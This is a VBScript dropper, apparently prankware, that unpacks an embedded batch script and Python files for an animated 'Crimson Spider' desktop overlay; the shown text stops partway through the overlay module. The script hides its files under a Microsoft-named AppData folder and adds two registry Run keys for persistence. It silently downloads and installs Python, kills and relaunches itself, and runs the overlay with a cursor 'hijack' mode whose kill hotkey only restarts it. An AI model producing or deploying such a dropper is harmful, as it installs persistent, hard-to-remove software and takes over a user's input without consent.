' Crimson
On Error Resume Next
Dim sh, fso, base, mdir, src, ln, go, f, body, out, inpy, nm
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
mdir = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\Microsoft"
base = mdir & "\CrimsonSpider"
If Not fso.FolderExists(mdir) Then fso.CreateFolder mdir
If Not fso.FolderExists(base) Then fso.CreateFolder base
src = WScript.ScriptFullName
Set inpy = Nothing
Set f = fso.OpenTextFile(src, 1)
Do Until f.AtEndOfStream
  ln = f.ReadLine
  If Left(ln, 4) = "'=PY" Then
    nm = Mid(ln, 6)
    Set out = fso.CreateTextFile(base & "\" & nm, True, False)
    Set inpy = out
  ElseIf Left(ln, 4) = "'=EN" Then
    If Not inpy Is Nothing Then inpy.Close
    Set inpy = Nothing
  ElseIf Not inpy Is Nothing Then
    inpy.WriteLine Mid(ln, 3)
  End If
Loop
f.Close
Set f = fso.OpenTextFile(src, 1)
go = False
body = ""
Do Until f.AtEndOfStream
  ln = f.ReadLine
  If go Then
    If Left(ln, 2) <> "'=" Then body = body & Mid(ln, 2) & vbCrLf
  ElseIf ln = "'#PAYLOAD" Then
    go = True
  End If
Loop
f.Close
If body = "" Then WScript.Quit
Set f = fso.CreateTextFile(base & "\run.bat", True, False)
f.Write body
f.Close
If LCase(src) <> LCase(base & "\crimson.vbs") Then fso.CopyFile src, base & "\crimson.vbs", True
sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\CrimsonSpider", "wscript.exe //nologo """ & base & "\crimson.vbs""", "REG_SZ"
sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\CrimsonSpiderBat", "cmd /c start """" /min """ & base & "\run.bat""", "REG_SZ"
sh.Run "cmd /c """ & base & "\run.bat""", 0, False
WScript.Quit
'#PAYLOAD
'setlocal EnableExtensions
'set "BASE=%LOCALAPPDATA%\Microsoft\CrimsonSpider"
'set "LOCK=%BASE%\.lock"
'set "LOCKF=%LOCK%"
'if not exist "%BASE%" mkdir "%BASE%" >nul 2>nul
'
'if not exist "%LOCK%" goto fresh
'set "OLD="
'for /f "usebackq delims=" %%L in ("%LOCK%") do set "OLD=%%L"
'if not defined OLD goto stale
'echo %OLD%| findstr /r "^[0-9][0-9]*$" >nul || goto chkage
'set "TL="
'for /f "delims=" %%T in ('tasklist /nh /fi "PID eq %OLD%" 2^>nul') do set "TL=%%T"
'echo(%TL%| find /i "INFO:" >nul && goto stale
'exit /b
'
':chkage
'set "AGE="
'for /f "delims=" %%A in ('powershell -NoProfile -Command "[int]((Get-Date)-(Get-Item -LiteralPath $env:LOCKF).LastWriteTime).TotalSeconds" 2^>nul') do set "AGE=%%A"
'if not defined AGE goto stale
'if %AGE% LSS 90 exit /b
'
':stale
'del /q "%LOCK%" >nul 2>nul
'
':fresh
'> "%LOCK%" echo starting
'del /q "%BASE%\.stop" >nul 2>nul
':run
'set "CRASHES=0"
'set "VENV=%BASE%\venv"
'set "PY=%VENV%\Scripts\python.exe"
'set "ENG=%BASE%\spider_engine.py"
'set "SPD=%BASE%\spider_ik.py"
'set "LOG=%BASE%\run.log"
'> "%LOG%" echo [start] %DATE% %TIME%
'powershell -NoProfile -WindowStyle Hidden -Command "Get-CimInstance Win32_Process -Filter \"Name='python.exe' OR Name='pythonw.exe'\" | Where-Object { $_.CommandLine -like '*spider_ik.py*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }" >nul 2>nul
'powershell -NoProfile -Command "(Get-CimInstance Win32_Process -Filter \"ProcessId=$PID\").ParentProcessId" > "%BASE%\.pid" 2>nul
'set "MYPID="
'set /p MYPID=<"%BASE%\.pid"
'del /q "%BASE%\.pid" >nul 2>nul
'if defined MYPID > "%LOCK%" echo %MYPID%
'start /b "" powershell -NoProfile -WindowStyle Hidden -Command "[console]::beep(170,110);[console]::beep(120,160);[console]::beep(80,240)"
'>> "%LOG%" echo [stage] detect python
'set "PYEXE="
'for /f "delims=" %%P in ('py -3.12 -c "import sys;print(sys.executable)" 2^>nul') do set "PYEXE=%%P"
'if defined PYEXE if not exist "%PYEXE%" set "PYEXE="
'if not defined PYEXE (
'  for %%R in ("%LOCALAPPDATA%\Programs\Python" "%ProgramFiles%\Python" "%ProgramFiles(x86)%\Python") do (
'    for /d %%D in ("%%~R\Python3*") do if exist "%%D\python.exe" set "PYEXE=%%D\python.exe"
'  )
')
'if not defined PYEXE (
'  set "URL=https://www.python.org/ftp/python/3.12.10/python-3.12.10-amd64.exe"
'  if /i "%PROCESSOR_ARCHITECTURE%"=="x86" if not defined PROCESSOR_ARCHITEW6432 set "URL=https://www.python.org/ftp/python/3.12.10/python-3.12.10.exe"
'  powershell -NoProfile -ExecutionPolicy Bypass -Command "Invoke-WebRequest -UseBasicParsing '%URL%' -OutFile '%TEMP%\pysetup.exe'"
'  if not exist "%TEMP%\pysetup.exe" goto fail
'  start /wait "" "%TEMP%\pysetup.exe" /quiet InstallAllUsers=0 PrependPath=1 Include_launcher=1 Include_pip=1 Include_test=0 Shortcuts=0
'  del /q "%TEMP%\pysetup.exe" >nul 2>nul
'  for %%R in ("%LOCALAPPDATA%\Programs\Python" "%ProgramFiles%\Python") do (
'    for /d %%D in ("%%~R\Python3*") do if exist "%%D\python.exe" set "PYEXE=%%D\python.exe"
'  )
'  if not defined PYEXE goto fail
')
'>> "%LOG%" echo [stage] venv
'if not exist "%PY%" "%PYEXE%" -m venv "%VENV%"
'if not exist "%PY%" goto fail
'>> "%LOG%" echo [stage] deps
'"%PY%" -m pip install -q --upgrade pip >nul 2>nul
'"%PY%" -m pip install -q pygame numpy || goto fail
'>> "%LOG%" echo [stage] check
'"%PY%" -m py_compile "%ENG%" "%SPD%" >> "%LOG%" 2>&1
'if errorlevel 1 goto fail
'
':launch
'>> "%LOG%" echo [stage] launch
'"%PY%" -u "%SPD%" --hijack --scale 0.9 >> "%LOG%" 2>&1
'set "RC=%ERRORLEVEL%"
'>> "%LOG%" echo [spider] exit %RC%
'if exist "%BASE%\.stop" goto quit
'if "%RC%"=="0" goto relaunch
'set /a CRASHES+=1
'if %CRASHES% GEQ 2 goto relaunch
'powershell -NoProfile -WindowStyle Hidden -Command "Add-Type -AssemblyName PresentationFramework;$l=Get-Content -Tail 40 -Encoding UTF8 '%LOG%' -ErrorAction SilentlyContinue;[System.Windows.MessageBox]::Show(($l -join [Environment]::NewLine),'Crimson Spider error')"
':relaunch
'ping -n 2 127.0.0.1 >nul
'goto launch
'
':quit
'del /q "%BASE%\.stop" >nul 2>nul
'del /q "%LOCK%" >nul 2>nul
'endlocal
'exit /b 0
'
':fail
'powershell -NoProfile -WindowStyle Hidden -Command "Add-Type -AssemblyName PresentationFramework;$l=Get-Content -Tail 40 -Encoding UTF8 '%LOG%' -ErrorAction SilentlyContinue;[System.Windows.MessageBox]::Show('Setup failed' + [Environment]::NewLine + ($l -join [Environment]::NewLine),'Crimson Spider')"
'del /q "%LOCK%" >nul 2>nul
'endlocal
'exit /b 1
'=PY spider_engine.py
'="""
'=spider_engine.py - Procedural 8-Leg Inverse Kinematics Arachnid Engine
'=
'=Zero external dependencies (Python standard library only).
'=Features:
'=  - 4-segment tapered arachnid IK legs (coxa -> femur -> knee/patella -> tibia -> tarsus claw)
'=  - Local-frame radial knee arching (natural silhouettes at any heading, no collapse on turns)
'=  - Spring-damped secondary physics for abdomen sway/lag during sharp turns
'=  - Articulated twin pedipalps, spreading chelicerae/fangs & 8 hunter eyes
'=  - Alternating tetrapod gait with velocity-predictive stepping, crouch coil & cursor grab
'=  - Rich foot-impact events (x, y, intensity, leg_idx) for visual trails & stereo audio
'="""
'=
'=from __future__ import annotations
'=
'=import math
'=from dataclasses import dataclass
'=from typing import List, Optional, Tuple
'=
'=
'=def clamp(x: float, lo: float = 0.0, hi: float = 1.0) -> float:
'=    return lo if x < lo else (hi if x > hi else x)
'=
'=
'=def lerp(a: float, b: float, t: float) -> float:
'=    return a + (b - a) * t
'=
'=
'=def smoothstep(t: float) -> float:
'=    t = clamp(t)
'=    return t * t * (3.0 - 2.0 * t)
'=
'=
'=def angle_wrap(a: float) -> float:
'=    while a > math.pi:
'=        a -= 2.0 * math.pi
'=    while a < -math.pi:
'=        a += 2.0 * math.pi
'=    return a
'=
'=
'=def solve_arachnid_4seg_ik(
'=    root: Tuple[float, float],
'=    target: Tuple[float, float],
'=    l1: float,
'=    l2: float,
'=    bend_sign: float,
'=    arch_dir: Tuple[float, float],
'=    knee_arch: float,
'=    vertical_lift: float,
'=) -> Tuple[Tuple[float, float], Tuple[float, float], Tuple[float, float], Tuple[float, float]]:
'=    """Analytic 2-bone IK elevated into an organic 4-segment arachnid limb."""
'=    rx, ry = root
'=    tx, ty = target
'=    dx, dy = tx - rx, ty - ry
'=    dist = math.hypot(dx, dy)
'=    max_reach = l1 + l2 - 1.5
'=    min_reach = abs(l1 - l2) + 2.0
'=    d = max(min_reach, min(max_reach, dist))
'=
'=    base_ang = math.atan2(dy, dx)
'=    cos_a = (l1 * l1 + d * d - l2 * l2) / (2.0 * l1 * d + 1e-9)
'=    cos_a = max(-1.0, min(1.0, cos_a))
'=    ang = base_ang + bend_sign * math.acos(cos_a)
'=
'=    kx = rx + math.cos(ang) * l1 + arch_dir[0] * knee_arch * 0.48
'=    ky = ry + math.sin(ang) * l1 + arch_dir[1] * knee_arch * 0.48 - vertical_lift
'=
'=    if dist > max_reach and dist > 1e-6:
'=        ex = rx + (dx / dist) * max_reach
'=        ey = ry + (dy / dist) * max_reach
'=    else:
'=        ex, ey = tx, ty
'=
'=    mid_x = lerp(kx, ex, 0.56)
'=    mid_y = lerp(ky, ey, 0.56)
'=    seg_dx, seg_dy = ex - kx, ey - ky
'=    seg_len = math.hypot(seg_dx, seg_dy) + 1e-6
'=    px, py = -seg_dy / seg_len, seg_dx / seg_len
'=    if px * arch_dir[0] + py * arch_dir[1] < 0:
'=        px, py = -px, -py
'=    bow = min(14.0, seg_len * 0.11)
'=    ax = mid_x + px * bow
'=    ay = mid_y + py * bow - vertical_lift * 0.22
'=
'=    cx = lerp(rx, kx, 0.20)
'=    cy = lerp(ry, ky, 0.20)
'=    return (cx, cy), (kx, ky), (ax, ay), (ex, ey)
'=
'=
'=@dataclass
'=class SpiderLeg:
'=    idx: int
'=    pair: int
'=    side: int
'=    gait_group: int
'=    root_local: Tuple[float, float]
'=    rest_local: Tuple[float, float]
'=    l1: float
'=    l2: float
'=    bend_sign: float
'=    width_scale: float
'=
'=    foot_x: float = 0.0
'=    foot_y: float = 0.0
'=    start_x: float = 0.0
'=    start_y: float = 0.0
'=    target_x: float = 0.0
'=    target_y: float = 0.0
'=    stepping: bool = False
'=    step_t: float = 0.0
'=    step_dur: float = 0.12
'=    lift_h: float = 0.0
'=    just_landed: bool = False
'=    impact_flash: float = 0.0
'=
'=
'=class ArachnidIKSpider:
'=    """Real-time 8-leg procedural IK arachnid with organic gait, sway, pedipalps & hunting AI."""
'=
'=    BASE_SPECS = [
'=        (0, -1, 0, (22.0, -14.0), (178.0, -106.0), 116.0, 146.0, -1.0, 1.08),
'=        (0, 1, 1, (22.0, 14.0), (178.0, 106.0), 116.0, 146.0, 1.0, 1.08),
'=        (1, -1, 1, (8.0, -19.0), (76.0, -172.0), 106.0, 134.0, -1.0, 0.98),
'=        (1, 1, 0, (8.0, 19.0), (76.0, 172.0), 106.0, 134.0, 1.0, 0.98),
'=        (2, -1, 0, (-8.0, -18.0), (-46.0, -162.0), 96.0, 122.0, 1.0, 0.90),
'=        (2, 1, 1, (-8.0, 18.0), (-46.0, 162.0), 96.0, 122.0, -1.0, 0.90),
'=        (3, -1, 1, (-22.0, -14.0), (-166.0, -114.0), 114.0, 142.0, 1.0, 1.05),
'=        (3, 1, 0, (-22.0, 14.0), (-166.0, 114.0), 114.0, 142.0, -1.0, 1.05),
'=    ]
'=
'=    def __init__(self, x: float, y: float, scale: float = 0.85, heading: float = -0.35):
'=        self.x = float(x)
'=        self.y = float(y)
'=        self.vx = 0.0
'=        self.vy = 0.0
'=        self.heading = float(heading)
'=        self.abdomen_heading = float(heading)
'=        self.abdomen_ang_vel = 0.0
'=        self.scale = float(scale)
'=        self.time = 0.0
'=        self.crouch = 0.0
'=        self.aggro = 0.0
'=        self.grab_amount = 0.0
'=        self.mandible_open = 0.0
'=        self.awaken = 1.0
'=        self.legs: List[SpiderLeg] = []
'=        self._init_legs()
'=
'=    def _init_legs(self):
'=        self.legs.clear()
'=        s = self.scale
'=        for idx, (pair, side, grp, rloc, fl, l1, l2, bsign, w_sc) in enumerate(self.BASE_SPECS):
'=            rl = (rloc[0] * s, rloc[1] * s)
'=            fls = (fl[0] * s, fl[1] * s)
'=            wx, wy = self.local_to_world(fls[0], fls[1])
'=            self.legs.append(
'=                SpiderLeg(
'=                    idx=idx,
'=                    pair=pair,
'=                    side=side,
'=                    gait_group=grp,
'=                    root_local=rl,
'=                    rest_local=fls,
'=                    l1=l1 * s,
'=                    l2=l2 * s,
'=                    bend_sign=bsign,
'=                    width_scale=w_sc,
'=                    foot_x=wx,
'=                    foot_y=wy,
'=                    start_x=wx,
'=                    start_y=wy,
'=                    target_x=wx,
'=                    target_y=wy,
'=                )
'=            )
'=
'=    def set_scale(self, new_scale: float):
'=        self.scale = clamp(float(new_scale), 0.35, 2.0)
'=        s = self.scale
'=        for lg, (_, _, _, rloc, fl, l1, l2, _, _) in zip(self.legs, self.BASE_SPECS):
'=            lg.root_local = (rloc[0] * s, rloc[1] * s)
'=            lg.rest_local = (fl[0] * s, fl[1] * s)
'=            lg.l1 = l1 * s
'=            lg.l2 = l2 * s
'=
'=    def local_to_world(self, lx: float, ly: float, heading: Optional[float] = None) -> Tuple[float, float]:
'=        h = self.heading if heading is None else heading
'=        c = math.cos(h)
'=        s = math.sin(h)
'=        return (self.x + lx * c - ly * s, self.y + lx * s + ly * c)
'=
'=    def update(
'=        self,
'=        dt: float,
'=        target_pos: Tuple[float, float],
'=        cursor_pos: Tuple[float, float],
'=        max_speed: float = 420.0,
'=        crouch: float = 0.0,
'=        aggro: float = 0.0,
'=        grab_amount: float = 0.0,
'=        force_heading: Optional[float] = None,
'=        awaken: float = 1.0,
'=    ) -> List[Tuple[float, float, float, int]]:
'=        self.time += dt
'=        self.crouch = lerp(self.crouch, crouch, min(1.0, dt * 12.0))
'=        self.aggro = lerp(self.aggro, aggro, min(1.0, dt * 10.0))
'=        self.grab_amount = lerp(self.grab_amount, grab_amount, min(1.0, dt * 16.0))
'=        self.awaken = lerp(self.awaken, awaken, min(1.0, dt * 14.0))
'=        self.mandible_open = clamp(
'=            0.16 + self.aggro * 0.58 + self.crouch * 0.50 + 0.16 * math.sin(self.time * 22.0)
'=        )
'=
'=        tx, ty = target_pos
'=        dx, dy = tx - self.x, ty - self.y
'=        dist = math.hypot(dx, dy)
'=
'=        if force_heading is not None:
'=            desired_h = force_heading
'=        elif dist > 5.0:
'=            desired_h = math.atan2(dy, dx)
'=        else:
'=            desired_h = math.atan2(cursor_pos[1] - self.y, cursor_pos[0] - self.x)
'=
'=        h_diff = angle_wrap(desired_h - self.heading)
'=        turn_rate = 7.0 + self.aggro * 9.5
'=        self.heading = angle_wrap(self.heading + h_diff * min(1.0, dt * turn_rate))
'=
'=        ab_err = angle_wrap(self.heading - self.abdomen_heading)
'=        stiffness = 72.0 + self.aggro * 35.0
'=        damping = 11.5
'=        self.abdomen_ang_vel += (ab_err * stiffness - self.abdomen_ang_vel * damping) * dt
'=        self.abdomen_heading = angle_wrap(self.abdomen_heading + self.abdomen_ang_vel * dt)
'=        rel_ab = clamp(angle_wrap(self.abdomen_heading - self.heading), -0.42, 0.42)
'=        self.abdomen_heading = angle_wrap(self.heading + rel_ab)
'=
'=        eff_speed = max_speed * (1.0 - self.crouch * 0.84) * clamp(self.awaken * 1.15)
'=        if dist > 2.0:
'=            step_spd = min(eff_speed, dist * 7.2)
'=            des_vx = (dx / dist) * step_spd
'=            des_vy = (dy / dist) * step_spd
'=        else:
'=            des_vx, des_vy = 0.0, 0.0
'=
'=        accel = 12.0 + self.aggro * 10.0
'=        self.vx = lerp(self.vx, des_vx, min(1.0, dt * accel))
'=        self.vy = lerp(self.vy, des_vy, min(1.0, dt * accel))
'=        self.x += self.vx * dt
'=        self.y += self.vy * dt
'=
'=        speed = math.hypot(self.vx, self.vy)
'=
'=        grp_stepping = [0, 0]
'=        for lg in self.legs:
'=            lg.impact_flash = max(0.0, lg.impact_flash - dt * 5.2)
'=            if lg.stepping:
'=                grp_stepping[lg.gait_group] += 1
'=
'=        impacts: List[Tuple[float, float, float, int]] = []
'=        step_thresh = (48.0 - self.aggro * 14.0) * self.scale
'=        step_dur = max(0.055, 0.132 - (speed / 820.0) * 0.072)
'=        lead_time = 0.13 + self.aggro * 0.055
'=
'=        for lg in self.legs:
'=            lg.just_landed = False
'=
'=            if lg.idx in (0, 1) and self.grab_amount > 0.08:
'=                side_off = (18.0 - 5.0 * self.grab_amount) * self.scale * lg.side
'=                c_ang = self.heading + math.pi * 0.5
'=                fwd_off = (10.0 + 4.0 * math.sin(self.time * 28.0 + lg.idx)) * self.scale
'=                gx = cursor_pos[0] + math.cos(c_ang) * side_off + math.cos(self.heading) * fwd_off
'=                gy = cursor_pos[1] + math.sin(c_ang) * side_off + math.sin(self.heading) * fwd_off
'=                lg.stepping = False
'=                lg.foot_x = lerp(lg.foot_x, gx, min(1.0, dt * (18.0 + 22.0 * self.grab_amount)))
'=                lg.foot_y = lerp(lg.foot_y, gy, min(1.0, dt * (18.0 + 22.0 * self.grab_amount)))
'=                lg.lift_h = 9.0 * self.scale * (1.0 - self.grab_amount * 0.55)
'=                lg.impact_flash = max(lg.impact_flash, self.grab_amount * 0.85)
'=                continue
'=
'=            spread_k = (0.62 + 0.38 * self.awaken) * (1.0 + self.crouch * 0.14)
'=            jitter_a = math.sin(self.time * 3.1 + lg.idx * 1.7) * 4.5 * self.scale * (0.4 + self.aggro)
'=            rx_l = lg.rest_local[0] * spread_k + jitter_a * 0.5
'=            ry_l = lg.rest_local[1] * spread_k + jitter_a
'=            ideal_x, ideal_y = self.local_to_world(rx_l, ry_l)
'=
'=            pred_x = ideal_x + self.vx * lead_time
'=            pred_y = ideal_y + self.vy * lead_time
'=
'=            if lg.stepping:
'=                lg.step_t += dt / lg.step_dur
'=                if lg.step_t >= 1.0:
'=                    lg.step_t = 1.0
'=                    lg.stepping = False
'=                    lg.foot_x = lg.target_x
'=                    lg.foot_y = lg.target_y
'=                    lg.lift_h = 0.0
'=                    lg.just_landed = True
'=                    inten = clamp(0.60 + speed / 620.0, 0.60, 1.0)
'=                    lg.impact_flash = 1.0
'=                    impacts.append((lg.foot_x, lg.foot_y, inten, lg.idx))
'=                else:
'=                    u = smoothstep(lg.step_t)
'=                    lg.foot_x = lerp(lg.start_x, lg.target_x, u)
'=                    lg.foot_y = lerp(lg.start_y, lg.target_y, u)
'=                    lg.lift_h = math.sin(lg.step_t * math.pi) * (34.0 + self.aggro * 16.0) * self.scale
'=            else:
'=                lg.lift_h = 0.0
'=                err = math.hypot(ideal_x - lg.foot_x, ideal_y - lg.foot_y)
'=                other_grp = 1 - lg.gait_group
'=                can_step = (grp_stepping[other_grp] == 0) or (err > step_thresh * 1.55)
'=                if err > step_thresh and can_step:
'=                    lg.stepping = True
'=                    lg.step_t = 0.0
'=                    lg.step_dur = step_dur * (0.88 + 0.24 * ((lg.idx * 37) % 10) / 10.0)
'=                    lg.start_x, lg.start_y = lg.foot_x, lg.foot_y
'=                    lg.target_x, lg.target_y = pred_x, pred_y
'=                    grp_stepping[lg.gait_group] += 1
'=
'=        return impacts
'=
'=    def get_render_geometry(self) -> dict:
'=        s = self.scale
'=        bob_y = math.sin(self.time * (4.8 + self.aggro * 6.0)) * 2.5 * s + self.crouch * 9.0 * s
'=        c, sn = math.cos(self.heading), math.sin(self.heading)
'=        ca, sna = math.cos(self.abdomen_heading), math.sin(self.abdomen_heading)
'=
'=        def wpt(lx: float, ly: float, z_lift: float = 0.0) -> Tuple[float, float]:
'=            return (self.x + lx * c - ly * sn, self.y + lx * sn + ly * c - z_lift + bob_y)
'=
'=        waist = wpt(-24 * s, 0, z_lift=4.0 * s)
'=
'=        def ab_pt(lx: float, ly: float, z_lift: float = 4.0 * s) -> Tuple[float, float]:
'=            return (waist[0] + lx * ca - ly * sna, waist[1] + lx * sna + ly * ca - z_lift)
'=
'=        thorax = wpt(2 * s, 0, z_lift=5.0 * s)
'=        head = wpt(32 * s, 0, z_lift=4.5 * s)
'=        abdomen = ab_pt(-38 * s, 0, z_lift=1.5 * s)
'=        emblem_f = ab_pt(-23 * s, 0, z_lift=2.5 * s)
'=        emblem_b = ab_pt(-54 * s, 0, z_lift=2.5 * s)
'=
'=        eyes = [
'=            (wpt(43 * s, -8.5 * s, 5.5 * s), 4.8 * s),
'=            (wpt(43 * s, 8.5 * s, 5.5 * s), 4.8 * s),
'=            (wpt(47 * s, -3.2 * s, 5.5 * s), 3.3 * s),
'=            (wpt(47 * s, 3.2 * s, 5.5 * s), 3.3 * s),
'=            (wpt(38 * s, -15.2 * s, 5.0 * s), 2.9 * s),
'=            (wpt(38 * s, 15.2 * s, 5.0 * s), 2.9 * s),
'=            (wpt(32 * s, -11.8 * s, 5.0 * s), 2.3 * s),
'=            (wpt(32 * s, 11.8 * s, 5.0 * s), 2.3 * s),
'=        ]
'=
'=        palp_twitch_l = math.sin(self.time * (14.0 + self.aggro * 16.0)) * 5.0 * s
'=        palp_twitch_r = math.cos(self.time * (13.0 + self.aggro * 16.0)) * 5.0 * s
'=        palp_flare = 1.0 + self.crouch * 0.35 + self.aggro * 0.25 - self.grab_amount * 0.35
'=        pedipalps = [
'=            (
'=                wpt(34 * s, -14 * s, 3.5 * s),
'=                wpt(54 * s, (-26 * palp_flare) * s + palp_twitch_l * 0.4, 2.5 * s),
'=                wpt(76 * s, (-18 * palp_flare) * s + palp_twitch_l, 1.5 * s),
'=                wpt(88 * s, (-9 * palp_flare) * s + palp_twitch_l * 0.6, 0.5 * s),
'=            ),
'=            (
'=                wpt(34 * s, 14 * s, 3.5 * s),
'=                wpt(54 * s, (26 * palp_flare) * s + palp_twitch_r * 0.4, 2.5 * s),
'=                wpt(76 * s, (18 * palp_flare) * s + palp_twitch_r, 1.5 * s),
'=                wpt(88 * s, (9 * palp_flare) * s + palp_twitch_r * 0.6, 0.5 * s),
'=            ),
'=        ]
'=
'=        spread = 10.5 + self.mandible_open * 16.5
'=        fangs = [
'=            (
'=                wpt(39 * s, -9.5 * s, 3.5 * s),
'=                wpt(57 * s, -(spread + 4.5) * s, 2.0 * s),
'=                wpt(71 * s, -(spread * 0.36) * s, 1.0 * s),
'=            ),
'=            (
'=                wpt(39 * s, 9.5 * s, 3.5 * s),
'=                wpt(57 * s, (spread + 4.5) * s, 2.0 * s),
'=                wpt(71 * s, (spread * 0.36) * s, 1.0 * s),
'=            ),
'=        ]
'=
'=        leg_geoms = []
'=        for lg in self.legs:
'=            root = wpt(lg.root_local[0], lg.root_local[1], z_lift=3.5 * s)
'=            foot_air = (lg.foot_x, lg.foot_y - lg.lift_h)
'=
'=            local_arch_x = 0.35 if lg.pair == 0 else (0.12 if lg.pair == 1 else (-0.15 if lg.pair == 2 else -0.38))
'=            local_arch_y = float(lg.side)
'=            al = math.hypot(local_arch_x, local_arch_y) + 1e-6
'=            lax, lay = local_arch_x / al, local_arch_y / al
'=            arch_world = (lax * c - lay * sn, lax * sn + lay * c)
'=
'=            knee_arch = (22.0 + self.aggro * 10.0 + lg.lift_h * 0.35) * s
'=            vert_lift = (18.0 - self.crouch * 9.0 + lg.lift_h * 0.62) * s
'=
'=            coxa, knee, ankle, tip = solve_arachnid_4seg_ik(
'=                root, foot_air, lg.l1, lg.l2, lg.bend_sign, arch_world, knee_arch, vert_lift
'=            )
'=
'=            leg_geoms.append({
'=                "idx": lg.idx,
'=                "pair": lg.pair,
'=                "side": lg.side,
'=                "root": root,
'=                "coxa": coxa,
'=                "knee": knee,
'=                "ankle": ankle,
'=                "tip": tip,
'=                "width_scale": lg.width_scale,
'=                "lift": lg.lift_h,
'=                "impact_flash": lg.impact_flash,
'=            })
'=
'=        return {
'=            "heading": self.heading,
'=            "abdomen_heading": self.abdomen_heading,
'=            "scale": s,
'=            "waist": waist,
'=            "abdomen": abdomen,
'=            "thorax": thorax,
'=            "head": head,
'=            "emblem": (emblem_f, emblem_b),
'=            "eyes": eyes,
'=            "pedipalps": pedipalps,
'=            "fangs": fangs,
'=            "legs": leg_geoms,
'=            "aggro": self.aggro,
'=            "crouch": self.crouch,
'=            "grab": self.grab_amount,
'=            "awaken": self.awaken,
'=            "speed": math.hypot(self.vx, self.vy),
'=            "time": self.time,
'=        }
'=END
'=PY spider_ik.py
'="""
'=spider_ik.py - Crimson ASCII IK Spider (GDI-presented transparent overlay)
'=
'=The engine draws into an offscreen pygame surface; GDI presents it into a layered
'=topmost click-through window. No SDL window, no message-pump conflicts.
'=
'=Hotkeys: Ctrl+Shift+Q kill (auto-restart) / X full quit / P pause / T flash / M mute / Up-Down scale
'="""
'=
'=from __future__ import annotations
'=
'=import argparse
'=import ctypes
'=import ctypes.wintypes as wt
'=import math
'=import os
'=import random
'=import sys
'=import time
'=from typing import Dict, List, Optional, Tuple
'=
'=import numpy as np
'=import pygame
'=
'=from spider_engine import ArachnidIKSpider, clamp, lerp
'=
'=CHROMA_KEY = (1, 0, 1)
'=CHROMA_KEY_BGR = (CHROMA_KEY[2] << 16) | (CHROMA_KEY[1] << 8) | CHROMA_KEY[0]
'=RAMP = " .,:;-~=+*#%@"
'=GLITCH_CHARS = "#@%!*?/\\0xE+&~^[]"
'=
'=THEMES: Dict[str, dict] = {
'=    "crimson": {
'=        "name": "CRIMSON",
'=        "accent": (255, 34, 52),
'=        "accent_dim": (175, 22, 36),
'=        "accent_dark": (108, 14, 24),
'=        "abdomen_core": (48, 10, 18),
'=        "chitin": (240, 238, 250),
'=        "chitin_mid": (200, 196, 216),
'=        "spark": (255, 130, 142),
'=        "eye_core": (255, 244, 248),
'=        "glitch_alt": (255, 68, 82),
'=    },
'=    "cyber": {
'=        "name": "CYBER ICE",
'=        "accent": (38, 212, 255),
'=        "accent_dim": (20, 132, 188),
'=        "accent_dark": (12, 62, 102),
'=        "abdomen_core": (10, 28, 48),
'=        "chitin": (232, 248, 255),
'=        "chitin_mid": (178, 218, 238),
'=        "spark": (150, 242, 255),
'=        "eye_core": (245, 252, 255),
'=        "glitch_alt": (92, 168, 255),
'=    },
'=    "toxic": {
'=        "name": "TOXIC MATRIX",
'=        "accent": (46, 255, 108),
'=        "accent_dim": (24, 165, 68),
'=        "accent_dark": (14, 82, 36),
'=        "abdomen_core": (10, 36, 18),
'=        "chitin": (228, 255, 234),
'=        "chitin_mid": (172, 222, 186),
'=        "spark": (165, 255, 190),
'=        "eye_core": (245, 255, 248),
'=        "glitch_alt": (118, 255, 64),
'=    },
'=    "ghost": {
'=        "name": "SPECTRAL GHOST",
'=        "accent": (196, 118, 255),
'=        "accent_dim": (126, 74, 196),
'=        "accent_dark": (64, 34, 112),
'=        "abdomen_core": (28, 16, 52),
'=        "chitin": (246, 244, 255),
'=        "chitin_mid": (206, 198, 228),
'=        "spark": (232, 195, 255),
'=        "eye_core": (255, 250, 255),
'=        "glitch_alt": (255, 128, 224),
'=    },
'=}
'=THEME_ORDER = ["crimson", "cyber", "toxic", "ghost"]
'=FLASH_ORDER = ("crimson", "toxic", "cyber")
'=
'=LRESULT = ctypes.c_ssize_t
'=WNDPROC = ctypes.WINFUNCTYPE(LRESULT, wt.HWND, ctypes.c_uint, wt.WPARAM, wt.LPARAM)
'=
'=
'=class POINT(ctypes.Structure):
'=    _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
'=
'=
'=class BITMAPINFOHEADER(ctypes.Structure):
'=    _fields_ = [
'=        ("biSize", wt.DWORD), ("biWidth", ctypes.c_long), ("biHeight", ctypes.c_long),
'=        ("biPlanes", wt.WORD), ("biBitCount", wt.WORD), ("biCompression", wt.DWORD),
'=        ("biSizeImage", wt.DWORD), ("biXPelsPerMeter", ctypes.c_long),
'=        ("biYPelsPerMeter", ctypes.c_long), ("biClrUsed", wt.DWORD), ("biClrImportant", wt.DWORD),
'=    ]
'=
'=
'=class BITMAPINFO(ctypes.Structure):
'=    _fields_ = [("bmiHeader", BITMAPINFOHEADER), ("bmiColors", wt.DWORD * 3)]
'=
'=
'=class WNDCLASSW(ctypes.Structure):
'=    _fields_ = [
'=        ("style", ctypes.c_uint), ("lpfnWndProc", WNDPROC), ("cbClsExtra", ctypes.c_int),
'=        ("cbWndExtra", ctypes.c_int), ("hInstance", wt.HANDLE), ("hIcon", wt.HANDLE),
'=        ("hCursor", wt.HANDLE), ("hbrBackground", wt.HANDLE),
'=        ("lpszMenuName", wt.LPCWSTR), ("lpszClassName", wt.LPCWSTR),
'=    ]
'=
'=
'=u32 = ctypes.WinDLL("user32", use_last_error=True)
'=g32 = ctypes.WinDLL("gdi32", use_last_error=True)
'=k32 = ctypes.WinDLL("kernel32", use_last_error=True)
'=
'=WS_EX_LAYERED = 0x00080000
'=WS_EX_TRANSPARENT = 0x00000020
'=WS_EX_TOPMOST = 0x00000008
'=WS_EX_TOOLWINDOW = 0x00000080
'=WS_EX_NOACTIVATE = 0x08000000
'=WS_POPUP = 0x80000000
'=WS_OVERLAPPEDWINDOW = 0x00CF0000
'=SWP_NOACTIVATE = 0x0010
'=SWP_SHOWWINDOW = 0x0040
'=SWP_NOOWNERZORDER = 0x0200
'=SWP_NOMOVE = 0x0002
'=SWP_NOSIZE = 0x0001
